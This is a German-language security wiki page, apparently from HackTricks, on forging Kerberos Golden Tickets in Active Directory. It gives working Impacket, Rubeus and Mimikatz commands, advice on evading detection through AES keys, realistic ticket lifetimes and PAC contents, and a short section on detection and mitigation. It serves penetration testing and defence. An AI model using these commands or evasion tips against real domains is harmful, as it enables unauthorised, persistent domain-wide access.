# Goldenes Ticket

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="golden-ticket-1"></span>Golden Ticket

Ein **Golden-Ticket** -Angriff besteht in der **Erstellung eines legitimen Ticket Granting Tickets (TGT), das einen beliebigen Benutzer imitiert** mithilfe des **NTLM-Hashes des krbtgt-Kontos in Active Directory (AD)**. Diese Technik ist besonders vorteilhaft, da sie **den Zugriff auf jeden Dienst und jeden Computer** innerhalb der Domäne als der imitierte Benutzer ermöglicht. Es ist wichtig, daran zu denken, dass die **Anmeldedaten des krbtgt-Kontos niemals automatisch aktualisiert werden**.<sup>[[1]](#references)</sup>

Um den **NTLM-Hash** des krbtgt-Kontos zu erhalten, stehen verschiedene Methoden zur Verfügung. Er kann aus dem **Prozess Local Security Authority Subsystem Service (LSASS)** oder der **Datei NT Directory Services (NTDS.dit)** extrahiert werden, die sich auf einem beliebigen Domänencontroller (DC) innerhalb der Domäne befindet. Eine weitere Möglichkeit, diesen NTLM-Hash zu erhalten, ist **ein DCsync-Angriff** , der sich mit Tools wie dem **Modul lsadump::dcsync** in Mimikatz oder dem **Skript secretsdump.py** von Impacket ausführen lässt. Dabei ist zu beachten, dass für diese Vorgänge in der Regel **Domänenadministratorrechte oder eine vergleichbare Zugriffsstufe erforderlich sind**.<sup>[[2]](#references)</sup>

Der NTLM-Hash eignet sich zwar für diesen Zweck, aus Gründen der Betriebssicherheit wird jedoch **dringend empfohlen** , **Tickets mit den Kerberos-Schlüsseln des Advanced Encryption Standard (AES) (AES128 und AES256) zu fälschen** . Das ist in modernen Domänen besonders wichtig, da die **Verwendung von RC4 schrittweise eingestellt wird** und in der Kerberos-Telemetrie deutlich stärker auffällt.<sup>[[5]](#references)</sup>

```bash:From Linux
python ticketer.py -nthash 25b2076cda3bfd6209161a6c78a69c1c -domain-sid S-1-5-21-1339291983-1349129144-367733775 -domain jurassic.park stegosaurus
export KRB5CCNAME=/root/impacket-examples/stegosaurus.ccache
python psexec.py jurassic.park/stegosaurus@lab-wdc02.jurassic.park -k -no-pass
```

```bash:From Windows
# Rubeus
## The /ldap command will get the details from the LDAP (so you don't need to put the SID)
## The /printcmd option will print the complete command if later you want to generate a token offline
.\Rubeus.exe golden /rc4:<krbtgt_hash> /domain:<child_domain> /sid:<child_domain_sid> /sids:<parent_domain_sid>-519 /user:Administrator /ptt /ldap /nowrap /printcmd

# Example
.\Rubeus.exe golden /rc4:25b2076cda3bfd6209161a6c78a69c1c /domain:jurassic.park /sid:S-1-5-21-1339291983-1349129144-367733775 /user:stegosaurus /ptt /ldap /nowrap

#mimikatz
kerberos::golden /User:Administrator /domain:dollarcorp.moneycorp.local /sid:S-1-5-21-1874506631-3219952063-538504511 /krbtgt:ff46a9d8bd66c6efd77603da26796f35 /id:500 /groups:512 /startoffset:0 /endin:600 /renewmax:10080 /ptt
.\Rubeus.exe ptt /ticket:ticket.kirbi
klist #List tickets in memory

# Example using aes key
kerberos::golden /user:Administrator /domain:dollarcorp.moneycorp.local /sid:S-1-5-21-1874506631-3219952063-538504511 /aes256:430b2fdb13cc820d73ecf123dddd4c9d76425d4c2156b89ac551efb9d591a439 /ticket:golden.kirbi
```

### <span class="translation-source-anchor" id="modern-ticket-crafting-notes"></span>Hinweise zur Erstellung moderner Tickets

Wenn möglich, solltest du zuerst **LDAP und SYSVOL abfragen** und das Ticket anschließend anhand der tatsächlichen Domänenrichtlinie und PAC-Werte des Benutzers fälschen, anstatt diese manuell zu erfinden:<sup>[[4]](#references)</sup>

```bash
Rubeus.exe golden /aes256:<krbtgt_aes256> /user:<username> /ldap /printcmd /nowrap
```

- `/ldap` fragt beim DC Benutzer-, Gruppen-, NetBIOS- und Richtliniendaten ab, die zum Erstellen eines realistischeren PAC verwendet werden.
- `/printcmd` gibt eine Offline-Befehlszeile mit den abgerufenen PAC-Feldern aus. Das ist nützlich, wenn du später dasselbe Ticket fälschen möchtest, ohne erneut auf LDAP zuzugreifen.
- `/extendedupndns` fügt die neueren PAC-Elemente `UpnDns` hinzu, die `samAccountName` und die SID des Kontos enthalten.
- `/oldpac` entfernt die neueren PAC-Puffer `Requestor` und `Attributes`. Das ist hauptsächlich für Kompatibilitätstests in älteren Umgebungen nützlich, nicht für den standardmäßigen operativen Einsatz.

Aktuelle Impacket-Versionen unterstützen unter Linux ebenfalls das Hinzufügen der neueren PAC-Strukturen und das Festlegen einer realistischen Gültigkeitsdauer:

```bash
python3 ticketer.py -aesKey <krbtgt_aes256> -domain-sid <DOMAIN_SID> -domain <DOMAIN> \
  -user-id 500 -groups 512,513,518,519 -duration 10 \
  -extra-pac administrator
```

- `-duration` wird in **Stunden** angegeben. Der Standardwert beträgt **10 Jahre**, was auffällig ist.
- `-extra-pac` fügt die neueren PAC-Informationen `UPN_DNS` hinzu.
- `-old-pac` erzwingt das PAC-Layout älterer Versionen.
- `-extra-sid` ist nützlich, wenn das PAC zusätzliche SIDs benötigt, beispielsweise bei einer Rechteausweitung von einer untergeordneten auf eine übergeordnete Domäne, die unter [SID-History-Injection](sid-history-injection.md) behandelt wird.

**Sobald** das **Golden Ticket injiziert wurde**, kannst du auf die freigegebenen Dateien **(C$)** zugreifen und Dienste sowie WMI ausführen. Du kannst also **psexec** oder **wmiexec** verwenden, um eine Shell zu erhalten (anscheinend lässt sich über WinRM keine Shell öffnen).

### <span class="translation-source-anchor" id="bypassing-common-detections"></span>Gängige Erkennungsmethoden umgehen

Am häufigsten lässt sich ein Golden Ticket erkennen, indem man den **Kerberos-Datenverkehr auf dem Netzwerk überprüft** . Standardmäßig **signiert Mimikatz das TGT für 10 Jahre**, was bei späteren damit gestellten TGS-Anfragen als anomaler Wert auffällt.

`Lifetime : 3/11/2021 12:39:57 PM ; 3/9/2031 12:39:57 PM ; 3/9/2031 12:39:57 PM`

Verwenden Sie die Parameter `/startoffset`, `/endin` und `/renewmax`, um den Startversatz, die Dauer und die maximale Anzahl der Verlängerungen festzulegen (alle Angaben in Minuten).

```
Get-DomainPolicy | select -expand KerberosPolicy
```

Leider wird die Gültigkeitsdauer des TGT nicht in 4769-Ereignissen protokolliert, daher finden Sie diese Information nicht in den Windows-Ereignisprotokollen. Was sich jedoch korrelieren lässt, ist das **Auftreten von 4769-Ereignissen ohne vorheriges 4768-Ereignis**. Es ist **nicht möglich, ohne ein TGT ein TGS anzufordern**. Gibt es keinen Eintrag über die Ausstellung eines TGT, können wir daraus schließen, dass es offline gefälscht wurde.

In **neueren Windows-Versionen** bieten die Ereignis-IDs **4768** und **4769** außerdem deutlich bessere **Telemetriedaten zu Verschlüsselungstypen**. Ein gefälschtes TGT/TGS mit **RC4 (`0x17`)** lässt sich in einer Domäne, in der `krbtgt`, Clients und Dienste bereits AES-Schlüssel verwenden, viel leichter erkennen als noch vor einigen Jahren. Das ist ein weiterer Grund, **Golden Tickets mit AES-Schlüsseln** zu bevorzugen und die normale Kerberos-Richtlinie der Domäne möglichst genau einzuhalten.

Ein weiteres OPSEC-Problem ist die **Authentizität des PAC**. Tickets mit unmöglichen Gruppenmitgliedschaften, fehlenden neueren PAC-Puffern oder Kontometadaten, die nicht mit LDAP übereinstimmen, lassen sich leichter erkennen, wenn Verteidiger die PAC-Inhalte anhand der AD-Daten überprüfen. Wenn Sie ein TGT benötigen, das aussieht, als wäre es tatsächlich von einem DC ausgestellt worden, sehen Sie sich Folgendes an:

{{#ref}}
diamond-ticket.md
{{#endref}}

Auch die **Umgebungsbedingungen** schränken die Persistenz ein. Für das Konto `krbtgt` wird ein **Passwortverlauf von 2** gespeichert. Daher kann ein gefälschtes TGT nach dem **ersten** Zurücksetzen von `krbtgt` weiterhin gültig sein, wenn es mit dem vorherigen Schlüssel signiert wurde. Deshalb machen Verteidiger Golden Tickets ungültig, indem sie **das Passwort von `krbtgt` zweimal zurücksetzen** und zwischen den Zurücksetzungen mindestens die maximale Ticketlebensdauer der Domäne abwarten.<sup>[[3]](#references)</sup>

Um diese Erkennung zu **umgehen** , sehen Sie sich Diamond Tickets an.

### <span class="translation-source-anchor" id="mitigation"></span>Abwehrmaßnahmen

- 4624: Kontoanmeldung
- 4672: Administratoranmeldung
- `Get-WinEvent -FilterHashtable @{Logname='Security';ID=4672} -MaxEvents 1 | Format-List –Property`

Weitere kleine Maßnahmen, die Verteidiger ergreifen können: **Warnmeldungen zu 4769-Ereignissen für sensible Benutzer einrichten** , etwa für das standardmäßige Domänenadministratorkonto, und bei **RC4-Verwendung für `krbtgt`** in Domänen warnen, die normalerweise AES-Tickets ausstellen.<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Kerberos (II): Wie greift man Kerberos an?](https://www.tarlogic.com/blog/how-to-attack-kerberos/)
- [2] [Kerberos: Goldene Tickets](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/kerberos-golden-tickets)
- [3] [AD-Gesamtstrukturwiederherstellung – krbtgt-Kennwort zurücksetzen | Microsoft Learn](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/forest-recovery-guide/ad-forest-recovery-reset-the-krbtgt-password)
- [4] [GhostPack/Rubeus](https://github.com/GhostPack/Rubeus)
- [5] [Microsoft – Verwalten der RC4-Nutzung durch Kerberos-KDC für die Ausstellung von Dienstkontotickets (CVE-2026-20833)](https://support.microsoft.com/en-us/topic/how-to-manage-kerberos-kdc-usage-of-rc4-for-service-account-ticket-issuance-changes-related-to-cve-2026-20833-1ebcda33-720a-4da8-93c1-b0496e1910dc)

{{#include ../../banners/hacktricks-training.md}}
